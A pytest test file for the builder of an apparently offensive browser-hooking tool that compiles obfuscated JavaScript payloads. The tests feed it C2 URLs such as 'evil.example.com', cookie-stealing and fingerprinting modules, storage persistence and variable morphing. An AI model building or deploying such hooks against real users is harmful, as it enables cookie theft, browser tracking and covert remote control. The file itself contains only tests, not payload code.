"""Tests for hooklet_engine/builder.py — hooklet compilation."""

from __future__ import annotations

from pathlib import Path

import pytest

from hooklet_engine.builder import build_hooklet, _minify, _morph_variables

PROJECT = Path(__file__).resolve().parent.parent


class TestBuildHooklet:
    """Verify hooklet builder produces valid output."""

    def test_build_with_single_module(self):
        result = build_hooklet(
            name="test-recon",
            c2_url="http://10.0.0.1:8443",
            modules=["recon/fingerprint"],
            obfuscation=1,
        )
        assert result["payload"]
        assert result["size"] > 0
        assert result["sha256"]
        assert "recon/fingerprint" in result["modules_embedded"]
        assert "function" in result["payload"]

    def test_build_with_multiple_modules(self):
        result = build_hooklet(
            name="test-multi",
            c2_url="http://10.0.0.1:8443",
            modules=["recon/fingerprint", "creds/cookie_steal"],
            obfuscation=1,
        )
        assert len(result["modules_embedded"]) == 2

    def test_build_with_nonexistent_module_skips(self):
        result = build_hooklet(
            name="test-skip",
            c2_url="http://10.0.0.1:8443",
            modules=["recon/fingerprint", "nonexistent/module"],
            obfuscation=1,
        )
        assert "recon/fingerprint" in result["modules_embedded"]
        assert "nonexistent/module" not in result["modules_embedded"]

    def test_build_includes_c2_url(self):
        result = build_hooklet(
            name="test-url",
            c2_url="http://evil.example.com:9999",
            modules=[],
            obfuscation=0,
        )
        assert "evil.example.com:9999" in result["payload"]

    def test_build_ws_url_conversion(self):
        result = build_hooklet(
            name="test-ws",
            c2_url="https://c2.example.com",
            modules=[],
            obfuscation=0,
        )
        assert "wss://c2.example.com/ws" in result["payload"]

    def test_build_with_persistence(self):
        result = build_hooklet(
            name="test-persist",
            c2_url="http://10.0.0.1:8443",
            modules=["recon/fingerprint"],
            persistence=["storage"],
            obfuscation=0,
        )
        assert "HookStorage" in result["payload"] or "Persistence" in result["payload"]

    def test_output_file_created(self):
        result = build_hooklet(
            name="test-file",
            c2_url="http://10.0.0.1:8443",
            modules=["recon/fingerprint"],
            obfuscation=1,
        )
        output = Path(result["output_path"])
        assert output.exists()
        content = output.read_text(encoding="utf-8")
        assert len(content) == result["size"]
        # Clean up
        output.unlink(missing_ok=True)


class TestMinify:
    """Verify basic minification."""

    def test_removes_comments(self):
        code = "// comment\nvar x = 1;\n/* block */\nvar y = 2;"
        result = _minify(code)
        assert "// comment" not in result
        assert "block" not in result
        assert "var x = 1" in result

    def test_collapses_whitespace(self):
        code = "var   x   =   1;"
        result = _minify(code)
        assert "   " not in result


class TestMorphVariables:
    """Verify variable morphing."""

    def test_replaces_internal_names(self):
        code = "this._handlers = []; this._connected = false;"
        result = _morph_variables(code)
        assert "_handlers" not in result
        assert "_connected" not in result

    def test_preserves_non_targets(self):
        code = "var publicName = 'hello';"
        result = _morph_variables(code)
        assert "publicName" in result
